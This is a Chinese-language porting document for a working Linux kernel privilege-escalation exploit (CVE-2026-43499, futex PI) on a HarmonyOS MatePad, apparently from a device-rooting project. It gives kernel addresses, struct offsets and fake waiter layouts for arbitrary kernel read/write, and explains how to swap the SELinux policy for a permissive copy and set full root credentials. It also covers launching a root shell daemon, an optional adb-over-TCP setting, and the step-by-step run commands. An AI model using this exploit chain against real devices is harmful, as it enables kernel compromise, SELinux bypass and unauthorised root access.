# XYAO-W00 · GhostLock 移植 — 全流程文档

最后更新：2026-12-28
设备：HUAWEI MatePad Pro 11 英寸 2024 — **XYAO-W00** — HarmonyOS 4.2.0.251 — Linux 5.10.43

> 复核方法见 `docs/VERIFY.md`；源码在 `src/`；资产在 `assets/`。

---

## 0. 一句话

用 **CVE-2026-43499**（futex PI 的 `remove_waiter()` 缺陷）在 XYAO-W00 上从内核里拿到任意读写原语 →
把 SELinux policy 换成一个「白名单域 permissive」的内存副本 → 补全 cred/caps 得到 `uid=0` →
两个 PoC：`xyao-poc-check`（只查验权限并退出）、`xyao-poc-shell`（起一个本 boot 内持久的 root shell daemon）；
另有可选的 BakaSU late-load root 管理器模式 `xyao-root-mgr`（§9.4，详见 [docs/BAKASU-ADAPT.md](BAKASU-ADAPT.md)）。

---

## 1. 来源与参考

| 项目 / 作者                              | 用途                         | 链接                                                      |
| ---------------------------------------- | ---------------------------- | --------------------------------------------------------- |
| GhostLock-BRE — @natsuu233               | 原始 exploit（底座）         | https://github.com/natsuu233/GhostLock-BRE                |
| CVE-2026-43499-ALN — Misaka-Zhao         | 同 SoC 参考（Kirin 9000S）   | https://github.com/Misaka-Zhao/CVE-2026-43499-ALN         |
| GhostLock-Huawei-HWWLZ — Eknight-Eutopia | 路线参考（未实际使用）       | https://github.com/Eknight-Eutopia/GhostLock-Huawei-HWWLZ |
| vmlinux-to-elf — marin-m                 | 符号恢复工具                 | https://github.com/marin-m/vmlinux-to-elf                 |
| Linux v5.10.43 (gregkh)                  | 上游内核参考                 | https://github.com/gregkh/linux/tree/v5.10.43             |
| BakaSU（ALN v7 + XYAO HKIP 适配）        | root 管理器（late-load）参考 | `assets/bakasu/`、[docs/BAKASU-ADAPT.md](BAKASU-ADAPT.md) |

XYAO-W00 适配：Hakuin123（2026-12-20）

---

## 2. 设备与内核环境

| 项         | 值                                                                                                                       |
| ---------- | ------------------------------------------------------------------------------------------------------------------------ |
| 型号       | XYAO-W00（MatePad Pro 11 英寸 2024）                                                                                     |
| SoC        | Kirin 9000S（ARM64，CONFIG_ARM64_VA_BITS=39）                                                                            |
| 系统       | HarmonyOS 4.2.0.251                                                                                                      |
| 内核       | 5.10.43 #1 SMP PREEMPT，BiSheng clang 15.0.4，构建于 2026-09-11                                                          |
| adb serial | 不写死：脚本默认用 `$env:ANDROID_SERIAL`（或 `-Serial`）；都不给且只有一台设备时 adb 自动选。设备内路径 /data/local/tmp/ |

内核版本串（来自 `assets/boot251/Image.raw`，文件偏移 0x2bdb569 附近）：

    Linux version 5.10.43 (HarmonyOS@localhost) (BiSheng Mobile CPU STD 202.0.0.B043 clang version 15.0.4 (244ede6e545d), LLD 15.0.4) #1 SMP PREEMPT Fri Sep 11 20:00:21 CST 2026

`assets/config.txt`（设备 /proc/config.gz 解出）里的关键项：

    CONFIG_PREEMPT=y     CONFIG_HZ=250     CONFIG_PREEMPT_RCU=y   CONFIG_FUTEX=y
    CONFIG_KALLSYMS=y    CONFIG_RANDOMIZE_BASE=y   CONFIG_ARM64_VA_BITS=39
    CONFIG_DEBUG_LIST=y  CONFIG_DEBUG_SPINLOCK=y   CONFIG_SCHED_DEBUG=y  CONFIG_SCHED_INFO=y
    CONFIG_HARDENED_USERCOPY=y

---

## 3. 漏洞：CVE-2026-43499（futex PI 悬垂 rt_mutex_waiter）

- 位置：`kernel/locking/rtmutex.c` 的 `remove_waiter()`。
- v5.10.43 原版（我们 .248/.251 的代码就是它）写的是 **`current->pi_blocked_on = NULL;`**（见 `assets/upstream/rtmutex_5.10.43.c` L1076）。
  这句依赖「waiter->task == current」的前提；PI 的某些路径上两者错配 → 被清的是 current 的字段，
  `waiter->task->pi_blocked_on` 仍残留指向**栈上已失效的 waiter**（悬垂指针）。
  对 `remove_waiter`（链接地址 0xffffffc0105f4504）反汇编可见 `str xzr, [x19, #0xaf0]`、x19=sp_el0=current。
  （ALN 的 README 说 104.2.0.226C00 的修复是把这里改成清 `waiter->task->pi_blocked_on`，
  「旧利用链依赖的任务错配不再存在」。）
- 利用：用 `futex_wait_requeue_pi` 造出 PI 链上的 `rt_mutex_waiter`（它位于内核栈上，随后被
  `rt_sigreturn` 写回的用户寄存器区 vregs 涂成我们伪造的内容）；之后 `sched_setattr` 改优先级 →
  `rt_mutex_adjust_pi` → `rt_mutex_adjust_prio_chain` → 内核把伪造 waiter 当真处理 →
  走到 `__rb_erase_augmented` → **任意写**。
- 已确认 .251 与 .248 内核同一份（§4.4）→ .251 仍是这个未修写法（同 v5.10.43 原版）。
- 具体反汇编/推导见旧工作区 `xyaw00-port` 的 disasm 材料。

---

## 4. .251 的 boot 镜像与符号

### 4.1 怎么拿到的

成功后（root shell）里：

    ls -l /dev/block/by-name
    dd if=/dev/block/by-name/boot of=/data/local/tmp/rootdump_boot.img bs=1M

再 `adb pull` 到 `assets/boot251/`。

（`assets/boot251/` 的 4 个文件：boot.img、Image.raw、vmlinux.elf、symbols.kallsyms。
SHA256 的期望值写在 `scripts/verify_assets.py` 里面——跑它就会逐项核对；这些大镜像本地保留、不入库（.gitignore）。）

### 4.2 boot header

- magic `ANDROID!`，header_version 2，page_size 0x800
- kernel_size 0x18d24c1 (=26027201)，kernel_addr 0x80000，tags_addr 0x66000000
- ramdisk_size 0x1fb (507 B，boot 内嵌的那个只是占位；真正的 ramdisk 在单独的 ramdisk 分区，未保留)
- os_version 0x1800015a；cmdline 含 `androidboot.selinux=enforcing`

### 4.3 Image → Image.raw

- 从 page_size(0x800) 偏移取出 `Image`（26027201 B；中间产物，未保留，可由 boot.img 再解出）。**lz4 legacy 分块**：开头 magic `0x184c2102`，7 个块（6×8388608 + 1×5791752 = 56123400 B），末尾还有 u32 = 56123400 的结尾字段。
- 解压得 `Image.raw`（56123400 B）= arm64 Image：`text_offset=0`，`image_size=0x3af0000`，`flags=0xa`，magic `ARMd` @0x38。

### 4.4 对比 104.2.0.248：**同一份内核**

- 与旧工作区 `vendor/xyao_104.2.0.248_boot_extract/Image.raw` 逐字节比：**只差 67 字节 / 18 段**。分三类：
  - **26 B**：2 处 Linux version 构建日期串（各 13 B）——.251 `Fri Sep 11 20:00:21 CST 2026` / .248 `Tue Feb 24 16:15:35 CST 2026`；
  - **20 B**：GNU build-id（`.note.gnu.build-id`，0x2c98b50）；
  - **21 B**：3 处 newc cpio 头的 mtime 字段（0x2f327cb 附近，`AA3ED56` ↔ `99D5E28`，每处 7 B）。
- → 差异全是构建元数据（日期 / build-id / cpio mtime），没有代码/数据布局差异。
- vmlinux-to-elf 从 251 Image.raw 恢复出 `vmlinux.elf`（kallsyms_offsets @ 0x0223e780，基址 0xffffffc010000000），
  **220291** 条符号（220114 个不同名字；`symbols.kallsyms` 220291 行）；与 .248 的 `symbols.kallsyms` 做 (名字,地址) 比对：**0 个不同**。
- 关键符号（ELF symtab 实读）：

| 符号                       | 地址               |
| -------------------------- | ------------------ |
| \_text                     | 0xffffffc010000000 |
| \_etext                    | 0xffffffc012220000 |
| init_task                  | 0xffffffc0134f3180 |
| init_cred                  | 0xffffffc0133a7c18 |
| rt_mutex_adjust_prio_chain | 0xffffffc0105f4c4c |
| rt_mutex_adjust_pi         | 0xffffffc0101d264c |
| init_thread_union          | 0xffffffc012f64000 |
| selinux_state              | 0xffffffc013731c68 |

### 4.5 KASLR 与那个 0x80000

`arch/arm64/kernel/head.S`（v5.10.43）：

    adrp x23, __PHYS_OFFSET
    and  x23, x23, MIN_KIMG_ALIGN - 1     // 物理 misalignment（物理加载地址的低位）
    ...
    bl   kaslr_early_init
    orr  x23, x23, x0                     // 加上 KASLR offset

- `MIN_KIMG_ALIGN = SZ_2M`（arch/arm64/include/asm/boot.h）。
- `kaslr.c`：`mask = ((1UL << (VA_BITS_MIN-2)) - 1) & ~(SZ_2M-1); offset = BIT(VA_BITS_MIN-3) + (seed & mask);`
  → KASLR offset 是 **2 MiB 对齐**的。
- 本机多次成功都要 +0x80000（与 boot header 的 kernel_addr=0x80000 相符）。**这是推断**——没有直接读取过 x23 的寄存器值（见 VERIFY §C2）。
- `LEAK_ONLY` 的 slide（perf 采样内核 IP → 2MiB 直方图 → 取第一个「[x, x+64MiB) 覆盖>99%」的 x 再 − LINK_TEXT）
  得到的是 **2MiB 对齐的那部分**。

**结论**：`运行时地址 = 链接地址 + slide_leak + 0x80000`。

源码里 `SHIFT_ALL=80000` 的含义就是把这个物理 misalignment 加进各 `LINK_*`（`src/init_addrs.cpp:44-52`；不含 `LINK_TEXT` / `LINK_TEXTOFF` / `LINK_LINEAR_*`），并不是「.251 符号相对 .248 位移了 0x80000」。
证据：`assets/upstream/arm64_head_5.10.43.S` L108-109 / L455-460、`arm64_kaslr_5.10.43.c` L148-149、
`arm64_boot_5.10.43.h`（MIN_KIMG_ALIGN SZ_2M）。

---

## 5. 常量与偏移（全部来自 src/）

### 5.1 链接地址（src/const.h + src/selinux/const.h）

| 名称                   | 值                 |
| ---------------------- | ------------------ |
| LINK_TEXT              | 0xffffffc010000000 |
| LINK_DATA_START        | 0xffffffc012f63000 |
| LINK_DATA_END          | 0xffffffc013af0000 |
| LINK_BSS_START         | 0xffffffc013586008 |
| LINK_BSS_STOP          | 0xffffffc013ae33e0 |
| LINK_INIT_TASK         | 0xffffffc0134f3180 |
| LINK_TCPMEM_DATA       | 0xffffffc0134ab538 |
| LINK_SYSCTL_TCP_MEM    | 0xffffffc012f96678 |
| LINK_SELINUX_STATE     | 0xffffffc013731c68 |
| LINK_INIT_CRED         | 0xffffffc0133a7c18 |
| LINK_INIT_THREAD_UNION | 0xffffffc012f64000 |
| LINK_SLOT_SIZE         | 48                 |
| LINK_SLOT_MAX          | 78                 |

（LINK_SELINUX_STATE / LINK_INIT_CRED / LINK_INIT_THREAD_UNION 在 src/selinux/const.h:33,23,38；其余在 src/const.h）
（prim2：`LINK_UserReserveKbytes_DATA` 0xffffffc012fa68b0，`LINK_AdminReserveKbytes_DATA` = +0x40；见 src/prim2/prim2.h）

### 5.2 task_struct 偏移（src/selinux/const.h）

| 名称           |         值 | 说明                  |
| -------------- | ---------: | --------------------- |
| OFF_TASKS      |      0x6c0 | 实测（0x6d8 是错的）  |
| OFF_CHILDREN   |      0x800 |                       |
| OFF_SIBLING    |      0x810 |                       |
| OFF_REAL_CRED  |      0x9b8 |                       |
| OFF_CRED       |      0x9c0 |                       |
| OFF_COMM       |      0x9d0 | char comm[16]         |
| OFF_READ_BASE  |      0x6b8 | 单次读窗口起点        |
| IDX_TASKS_PREV |          2 | `(0x6c0+8-0x6b8)/8`   |
| IDX_REAL_CRED  |         96 |                       |
| IDX_CRED       |         97 |                       |
| IDX_COMM       |         99 |                       |
| READ_QWORDS    |        100 | 0x6b8 → comm(0x9d0)+8 |
| MAX_HOPS       |          5 |                       |
| PARENT_COMM    | "glroot!!" | 进程改名后的 comm     |

另有（来自 rt_mutex_adjust_pi 反汇编）：`task->prio +0x12c`、`task->pi_blocked_on +0xaf0`。

### 5.3 rt_mutex_waiter 布局（0x58 = 11 个 qword）—— src/tools.cpp:89-121

| idx  | 字段                                            |
| ---- | ----------------------------------------------- |
| 0..2 | rb tree: \_\_rb_parent_color, rb_right, rb_left |
| 3..5 | pi_tree_entry（未用）                           |
| 6    | task                                            |
| 7    | lock（→ 伪 rt_mutex）                           |
| 8    | @0x40/@0x44 vendor 字段(major/flags)            |
| 9    | prio (@0x48)                                    |
| 10   | deadline (@0x50)                                |

    layout0 = { (VICTIM-8)|1, PAYLOAD, 0, 0,0,0, INIT_TASK, LOCK, 0, 130, 0 }   // *VICTIM=PAYLOAD, *PAYLOAD=(VICTIM-8)|1
    layout1 = { PAYLOAD, 0, VICTIM, 0,0,0, INIT_TASK, LOCK, 0, 130, 0 }        // *VICTIM=PAYLOAD, *(PAYLOAD+8)=VICTIM
    layout2 = { VICTIM-8, 0, 0, 0,0,0, INIT_TASK, LOCK, 0, 130, 0 }            // *VICTIM=0

### 5.4 信号帧 / vregs 常量（src/const.h、src/signal/sig_handler.cpp:55）

| 名称       |      值 |
| ---------- | ------: |
| VREGS_OFF  |      16 |
| WAITER_IDX |      54 |
| WANT_PGOFF |   0xF60 |
| FRAME_OFF  |    0x80 |
| SS_SIZE    | 0x10000 |

- `vaddr = kstack_top − 0x4a0`（vregs 起点，sig_handler.cpp:55）
  - fake rt_mutex @ v+0x10（v[2..7]）
  - fake_w0 @ v+0x40（v[8..18]）
  - waiter @ v[54..64]（11 qword）

---

## 6. 全流程（8 步）

入口：`main()` → `hack_selinux_then_root()`（src/selinux/selinux.cpp）。

**① [1/8] 触发漏洞 · 构造 Prim**
`Prim::getInstance()`：创建 waiter 和 owner 两个线程（`consumer()` 是调用线程同步执行的，prim.cpp:386），`futex_wait_requeue_pi` → `-EDEADLK` →
`probe_kstack_top`（perf 采样 SP）得内核栈顶 T → SIGUSR1 handler + `rt_sigreturn` 把 vregs 区
（T−0x4a0）写成伪结构 → `sched_setattr` 消费 → `rt_mutex_adjust_prio_chain` → 任意写。
`w_ready / w_done` 握手；每消费一次用一个槽（POC check 那次 SLOT 0..8）——SLOT0 造出任意写+读原语，后面的 SLOT 做各次读写。

**② [2/8] 找自己的 task_struct**
从 `INIT_TASK` 出发沿 `tasks.prev` 走（最多 MAX_HOPS=5），找 comm 为 `glroot!!` 的 task
（进程先 prctl(PR_SET_NAME) 改名）。`OFF_TASKS=0x6c0`；单次读窗口 0x6b8 起 100 qword。

**③ [3/8] Prim2 构造**
`Prim2::getInstance()`：用 `/proc/sys/vm/user_reserve_kbytes`、`admin_reserve_kbytes` 的
pwrite 做「零寄生写」原语；设置自己的 CAP（setuid(0)）、备份并置 `selinux_state.prot=0`、
把 avc 上限设为 0（原 512）等。

**④ [4/8] 编辑 SELinux policy 的 permissive 副本**
读 `selinux_state->policy`（+104）的 632 字节（79 qword）→ 拷到 0 号 CPU idle 内核栈底
`init_thread_union+0x100`（没人用的 0x700 字节）→ 改 `permissive_map`：
`data[71]=node0(=base+0x300)`、`data[72]=highbit|protectable`；只为白名单域构造稀疏 `ebitmap node`
（每节点 64 字节，`maps` 仅目标位为 1，`startbit` 按 384 位块对齐）。默认白名单仅含 `shell`（1386）、`init`（821）、
`zygote`（1459）、`system_server`（1399）、`installd`（826）（由 `src/selinux/permissive_types.h` 从本机策略生成）；
`untrusted_app`、`netd` 等其余域保持原厂 Enforcing。换策略版本或固件必须重新生成编号表。

**⑤ [5/8] 换 selinux_state.policy 指针 + 清 AVC**
`write_rt(selinux_state+104, base_addr)`；清 `state->avc`（+96）的 512 项。

**⑥ [6/8] 补全 cred / capabilities**
读自己的 cred：`cred+0x20=0`（fsgid|securebits，清 SECBIT_NOROOT）、`+0x28=0`（cap_inheritable）、
`+0x40=0x1ffffffffff`（cap_bset 满）→ exec 时 commoncap 给出满 caps；若设 `XYAO_ROOT_MGR`，还会额外将
`cred+0x30`（`cap_permitted`）与 `cred+0x38`（`cap_effective`）写满为 `0x1ffffffffff`，供第 8 步直接执行 `chown`/`mount`。

**⑦ [7/8] 清零槽区 + 放锁收尾**
槽区逐个 write_rt 清零；`SLOT=0`；`Prim::cleanup_now()`（先放锁，避免内核再碰悬垂 waiter）。

**⑧ [8/8] 权限查验与模式收尾（check / daemon / root-mgr）**（PoC / 管理器分支，见 §9）

- 若设 `XYAO_ROOT_MGR` → 先在 kRW 仍可用时调用 `xyao_root_mgr_setup()` 完成签名窗口加载 LKM、`late-load` 与 `su` 部署；若失败则置 `XYAO_ROOT_MGR_SETUP_FAILED=1`
- 有 `XYAO_POC_CHECK` / `XYAO_POC_SHELL` / `XYAO_ROOT_MGR` 之一 → 默认先调 `Prim2::cleanup_leak()` 与 `close_leak_fds()`（除非设 `XYAO_KEEP_LEAK`），再调 `xyao_exec_self_verify()`：re-exec 自己（argv=`--verify`）
  走一遍 exec → `main.cpp:20` 的 `--verify` → `xyao_verify_main()`（`src/poc/pocmodes.cpp:173-179`）→ `xyao_check_permissions()`
  （exec 后 commoncap 已算出满 caps，所以在这里查才有意义）
- `XYAO_POC_CHECK` → 打印完 return → exit（不走 setprop）
- `XYAO_POC_SHELL` 或 `XYAO_ROOT_MGR`（且 `xyao_check_permissions()` 通过）→ `xyao_start_daemon_then_exit()`
- 都没设（原版 `ROOTSHELL=1`）→ `setprop persist.adb.tcp.port 5555` → `root_shell()`（exec /system/bin/sh -i）

---

## 7. 可靠性与默认优化

- **H1 机制（推断）**：线程退回用户态若命中 `thread_info.flags` 待办（如 tick、IPI 抢占），`do_notify_resume`（栈帧 `T−0x2e0`）及更深调度路径会向下覆盖栈上 `T−0x2f0` 处的伪造 waiter，导致消费失败并 panic（尚无动态栈直接实抓，仍属推断）。
- **默认优化**：
  - **物理核分离**：consumer 固定 CPU 4、waiter 固定 CPU 8（两者为非 SMT 兄弟的不同物理核，消除同逻辑 CPU 互抢；`scripts/poc-check.ps1`、`scripts/poc-shell.ps1`、`scripts/root-mgr.ps1` 运行前均校验 `Cpus_allowed_list` 必须含 4 和 8，否则中止）。
  - **消费窗口静默**：`Prim::consumer()` 从进入到 `sched_setattr` 返回之间不执行日志/文件 I/O，窗口外日志照常。
  - **XYAO 模式默认参数**：`main.cpp` 自动 `setenv`（不覆盖已有值）5 个参数：`SHIFT_ALL=80000`（物理对齐偏移，§4.5）、`DELTA=0`（取消消费前自旋延迟）、`SKIP_ZERO_WRITE=1`（遍历 `task_struct` 时跳过对 `sched_info.pcount`/`+0x6b8` 寄生写的清零修复，节省槽位）、`E4C_NICE0=1`（nice 保持 0 以减少重排）、`NO_GATE_LOG=1`（`sched_setattr` 返回后停点日志改 `pstr`）。
- **实测效果与边界**：
  - 分核 + 窗口静默使整链成功率显著提升：整链 **9/10** vs 未分核 **4/13**（Fisher 双侧 p≈0.0097，探索性小样本）。
  - **边界**：该结果仅适用于锁屏低负载条件，解锁态或高负载尚未验证，仍可能随机失败，不能视为保证。
  - **同 boot 约束**：一旦消费过任意 SLOT，每 boot 仅能运行一次（成功或崩溃后需重启）；仅在 `-EDEADLK` 阶段未触发就退出时（尚未消费），同 boot 可直接重试。

---

## 8. 相对 GhostLock-BRE 的移植改动

- `const.h / init_addrs.cpp`：XYAO 的链接地址；`SHIFT_ALL` 处理
- `selinux/const.h`：XYAO 的 task 偏移（0x6c0 等）、地址
- `prim2/`：XYAO 的 User/AdminReserveKbytes_DATA 等
- `signal/sig_handler.cpp`：vaddr = top − 0x4a0（原来 0x490 是错的）
- `prim/prim.cpp`：w_ready/w_done 握手、CPU 4/8 默认分核与消费窗口静默、[trace]、DELTA/E4C_NICE0/NO_GATE_LOG…
- `tools.cpp`：waiter 布局恢复 11 qword；layout 0/1/2
- `main.cpp`：`LEAK_ONLY` 早退、`XYAO_POC_*` / `XYAO_ROOT_MGR` 模式、`--client` 分发、默认 `setenv`
- `selinux/permissive_types.h`（**新**）：从本机策略提取的白名单 permissive 域编号表
- `mgr/rootmgr.{h,cpp}`（**新**）：BakaSU late-load 接入（签名窗口加载 ko、`late-load`、`su` overlay / `-NoSuOverlay`）
- `poc/pocmodes.{h,cpp}`（**新**，255 行）：权限查验、root daemon + client、xyao_step 进度行、`--verify` re-exec
- 其余从 GhostLock-BRE 原样保留

---

## 9. 两个 PoC 怎么用

两个 PoC 是同一份代码编译出来的**同一个二进制内容**，只是**文件名不同**；模式靠 env 选（`XYAO_POC_CHECK` / `XYAO_POC_SHELL`）。

设置 `XYAO_POC_*` 或 `XYAO_ROOT_MGR` 之一时，main 会自动 `setenv`（不覆盖已有值）以下已验证参数：
SHIFT_ALL=80000、DELTA=0、SKIP_ZERO_WRITE=1、E4C_NICE0=1、NO_GATE_LOG=1。
→ 你只需要再给 `SLIDE=0x…`。

### 9.1 通用前置

    adb push .\bin\xyao-poc-check /data/local/tmp/
    adb push .\bin\xyao-poc-shell /data/local/tmp/
    adb shell 'chmod 755 /data/local/tmp/xyao-poc-check /data/local/tmp/xyao-poc-shell'

    # 取本 boot 的 slide
    adb shell 'LEAK_ONLY=1 /data/local/tmp/xyao-poc-check'
    # → 输出里 [KASLR] 推算内核 KASLR 偏移: slide≈… GiB (0x… B)

（脚本 `scripts/poc-check.ps1` / `scripts/poc-shell.ps1` 会帮你做这些，并支持 `-TraceLog` 开启设备端 `XYAO_VERBOSE=1` 详细追踪日志。）

- 设备序列号不写死：脚本先看 `-Serial`，再 `$env:ANDROID_SERIAL`；都没设 → 不传 `-s`（adb 自己选唯一设备）。
- **默认会为你收尾**：第 8 步调 `cleanup_leak()` 把 sysctl 表还原（见 §10）；`-KeepLeak`（或手动 `XYAO_KEEP_LEAK=1`）跳过。

### 9.2 PoC #1 — `xyao-poc-check`（仅权限查验并退出）

    adb shell 'XYAO_POC_CHECK=1 SLIDE=0x<slide> /data/local/tmp/xyao-poc-check'

- 跑完 8 步 → 打印（核心摘要）：

      [XYAO-PROGRESS] (8/8) 权限查验与模式收尾（check / daemon / root-mgr）  [t=..., +...]
      ===== XYAO POC 权限查验 =====
      [check] 进程身份: getuid=0 geteuid=0 getgid=0 getegid=0 (root 权限已生效)
      [check] 进程凭据 (/proc/self/status): Uid=0 0 0 0 | Gid=0 0 0 0
      [check] 特权位掩码 (Cap): Inh=... | Prm=000001ffffffffff | Eff=000001ffffffffff | Bnd=000001ffffffffff (全满=000001ffffffffff)
      [check] SELinux 状态 (/sys/fs/selinux/enforce): 1 (Enforcing，仅白名单域已绕过)
      [check] root 写入验证 (/data/local/tmp/xyao_poc_check.txt): 成功 (uid=0 gid=0 mode=0600 size=28B)
      XYAO_POC_CHECK: PASS (uid=0 euid=0)

- 退出码 0；不做任何 shell、不起 daemon；写入的 proof 文件 `/data/local/tmp/xyao_poc_check.txt`。
- 实机验证：8/8 → `uid=0`、`CapPrm/CapEff/CapBnd = 000001ffffffffff`、proof 文件 `uid=0 gid=0 mode=0600 size=28`
  → `XYAO_POC_CHECK: PASS (uid=0 euid=0)`。

### 9.3 PoC #2 — `xyao-poc-shell`（查验后拿到持久 root shell）

    adb shell 'XYAO_POC_SHELL=1 SLIDE=0x<slide> /data/local/tmp/xyao-poc-shell'

成功后：打印同样的 check 结果，然后

    [persist] 正在后台启动持久 root shell 服务 (@xyao-rootshell，仅本次开机有效)...
    [persist] daemon pid NNN (已在后台运行)
    [persist]   设备端连入: /data/local/tmp/xyao-poc-shell --client
    [persist]   电脑端连入: pwsh -File .\scripts\poc-shell-client.ps1

然后（任何 adb shell 里）：

    /data/local/tmp/xyao-poc-shell --client            # 交互式 root shell
    /data/local/tmp/xyao-poc-shell --client -c 'id'     # 单条命令

**设计**：主进程 fork → 子进程 setsid（脱离 adb 会话，父进程 \_exit(0)）→ 开 **抽象 unix socket**
`@xyao-rootshell`（AF_UNIX，sun_path[0]='\0' + "xyao-rootshell"）→ listen → accept 后 fork →
dup2 到 0/1/2 → setgid(0); setuid(0) → execl("/system/bin/sh", "sh", "-i", nullptr)。
客户端 `--client`：connect 后 bidirectional relay（poll），或 -c 发一条命令 + exit。

**“持久”的边界**：daemon 一直活到 **重启**（本 boot 内）。**不是**开机自启、重启后就没了
（要开机自动 root 需要真正的持久化方案，这不在本工作区范围）。

- 实机验证：8/8 → PASS → `[persist] daemon pid 5757` → `--client -c 'id'` → `uid=0(root) ... context=u:r:shell:s0`；
  `ps` 见 `5757 root xyao-poc-shell`。
  （`sh -i` 走 socket 的 `sh: can't find tty fd` / `won't have full job control` 警告无害。）

### 9.4 可选：BakaSU late-load root 管理器

    pwsh -NoProfile -File .\scripts\root-mgr.ps1

#### 9.4.1 **命令行用法**

- 语法：`pwsh -NoProfile -File .\scripts\root-mgr.ps1 [-Serial <序列号>] [-KeepLeak] [-SkipSoftReboot] [-NoSuOverlay] [-ExtraEnv '<KEY=VALUE ...>'] [-BinPath <路径>]`
- 默认（无参数）：`pwsh -NoProfile -File .\scripts\root-mgr.ps1`（自动选唯一设备、默认执行 cleanup、就绪后自动执行 `ksud soft-reboot`、不追加环境变量、使用 `bin\xyao-root-mgr`；运行前校验 `Cpus_allowed_list` 含 CPU 4 和 8）

| 参数                          | 默认值                                                            | 作用                                                                                                                                               |
| ----------------------------- | ----------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------- |
| `-Serial <序列号>`            | 空（读取 `$env:ANDROID_SERIAL`，仍为空时由 `adb` 自动选唯一设备） | 指定 adb 设备序列号                                                                                                                                |
| `-KeepLeak`                   | 关闭（`$false`）                                                  | **存在安全风险**：设置 `XYAO_KEEP_LEAK=1`，跳过 `cleanup_leak()`，保留 `0666` 内核写通道到重启，仅供调试使用                                       |
| `-SkipSoftReboot`             | 关闭（`$false`）                                                  | 跳过 `XYAO_ROOT_MGR: READY` 后的默认 `ksud soft-reboot`；跳过后 Zygisk Next / LSPosed 等依赖 `post-fs-data` 与 `zygote` 重启的模块需手动软重启生效 |
| `-NoSuOverlay`                | 关闭（`$false`）                                                  | 设置 `XYAO_NO_SU_OVERLAY=1`，跳过 `/system/bin` 临时 overlay，仅在 `/data/local/tmp/xyao-su`（`0:2000 0750`）部署受控 `su`，并透传 `-NoSuOverlay` 给复核脚本（不可通过 `-ExtraEnv` 覆写） |
| `-ExtraEnv '<KEY=VALUE ...>'` | 空                                                                | 追加设备端环境变量到 exploit 命令前，例如 `-ExtraEnv 'XYAO_STRICT_MODULES=1'`（模块预检严格模式；默认 `/data/adb/modules` 非空时只提醒并继续）     |
| `-BinPath <路径>`             | `bin\xyao-root-mgr`                                               | 指定要推送执行的 root-mgr 二进制路径                                                                                                               |

在 exploit 第 8 步（`cleanup_leak()` 之前）通过签名短窗口加载经 XYAO HKIP 适配的 `bakasu-custom.ko`、执行 `libksud.so late-load` 并经临时 overlay 暴露 `/system/bin/su`，随后正常 cleanup、默认触发 `ksud soft-reboot`（等待新 `zygote64` 与 `sys.boot_completed=1` 恢复，`-SkipSoftReboot` 可跳过）并启动复核脚本 `scripts/verify-root-mgr.ps1`；仅本 boot 有效，同 boot 限一次。完整选型、接入细节、HKIP 补丁与实机回归证据见 [docs/BAKASU-ADAPT.md](BAKASU-ADAPT.md)。

#### 9.4.2 **临时 su 开关模块**

如需在设备端按需挂载或懒卸载全局 `/system/bin/su`，先构建并推送临时 su 开关模块：

```powershell
python .\scripts\verify_assets.py
python .\scripts\build-su-toggle-module.py
adb push .\bin\xyao-su-toggle.zip /data/local/tmp/xyao-su-toggle.zip
```

随后在 BakaSU Manager 的「模块 → 安装」中选择 `/data/local/tmp/xyao-su-toggle.zip`。也可在当前 boot 已 root 时用命令行刷入：

```powershell
adb shell "/system/bin/su -c '/data/adb/ksud module install /data/local/tmp/xyao-su-toggle.zip'"
# -NoSuOverlay 模式改用：
adb shell "/data/local/tmp/xyao-su -c '/data/adb/ksud module install /data/local/tmp/xyao-su-toggle.zip'"
```

首次安装若管理器提示需要重启，完整重启后重新运行 `root-mgr.ps1`；进入 late-load 后，在模块卡片点击「操作（Action）」即可切换 `/system/bin/su`。完整说明见 [docs/BAKASU-ADAPT.md#25-可选临时-su-开关模块](BAKASU-ADAPT.md#25-可选临时-su-开关模块)。

---

## 10. 风险与限制

- **每 boot 一次**：成功后同 boot 再跑会挂；失败要重启再试。
- **SELinux**：只是把 `selinux_state.policy` 换成内存里的 permissive 副本（hypervisor 保护的
  policy 没动），且 `permissive_map` 仅含白名单域（默认 `shell` / `init` / `zygote` / `system_server` / `installd`），普通 App 仍 Enforcing；`getenforce` 仍显示 Enforcing。重启恢复。
- **残留 sysctl 通道（POC 默认已收尾）**：flow 中途会把 user_reserve_kbytes / admin_reserve_kbytes 改成 0666、
  data 指针互指（任意内核写），把 tcp_mem 的 maxlen/data 改乱（任意读）。
  **POC 第 8 步默认调用 `Prim2::cleanup_leak()` 收尾**（`XYAO_KEEP_LEAK=1` / 脚本 `-KeepLeak` 跳过）：
  - mode/maxlen 写回原值（0644 / 8 / 24）→ 非 root 的写通道关闭
  - user/admin 两个 ctl_table 的 data 指针 + 值（131072 / 8192）完全恢复
  - 唯一残留：tcp_mem 的 data 指针还指着 admin 的 data 字段 → 0644 可读、会显示几个数（含一个内核指针）→ **只读泄漏**
    （写原语靠 user→admin 互指；状态搜索表明没法同时把 3 个指针全还原）
  - 带 `XYAO_KEEP_LEAK=1` 跳过清理 → 回到旧状态（0666 任意写）直到重启；调试用
  - 重启后一切消失
- 只在 XYAO-W00 / HarmonyOS 4.2.0.251 / 5.10.43 这套环境验证过，别处地址全不适用。
- PoC 本身的 root 是进程级 cred；BakaSU late-load 模式（§9.4）额外提供 Manager 与 `/system/bin/su`，但仍是本 boot 有效。

---

## 11. 文件清单

    README.md                      速览
    docs/XYAO-W00-ROOT-FLOW.md     ← 本文档
    docs/VERIFY.md                 复核清单
    docs/BAKASU-ADAPT.md           BakaSU late-load 选型/流程/HKIP 适配与验证
    src/                           适配源码（xyaw00-port/port 的拷贝 + POC 增量）
    src/selinux/permissive_types.h 本机策略白名单 permissive 域编号表
    src/mgr/rootmgr.{h,cpp}        root 管理器接入：签名窗口加载 ko、late-load、su overlay
    modules/xyao_su_toggle/        可选临时 su 开关 KernelSU 模块源码
    build.ps1                      编译（NDK r23b clang++，--target=aarch64-linux-android31；NDK 目录读 ndk_path.txt，缺失时回退 $env:ANDROID_NDK_ROOT）
    ndk_path.txt                   NDK 目录（本机）
    bin/xyao-poc-check             PoC #1
    bin/xyao-poc-shell             PoC #2
    bin/xyao-root-mgr              PoC + BakaSU late-load 的管理器构建
    bin/xyao-su-toggle.zip         临时 su 开关模块打包产物
    scripts/poc-check.ps1          PoC #1 runner (pwsh 7)
    scripts/poc-shell.ps1          PoC #2 runner
    scripts/poc-shell-client.ps1   daemon 客户端
    scripts/root-mgr.ps1           一键 BakaSU late-load（含预装 Manager / push / 状态门禁 / 自动软重启）
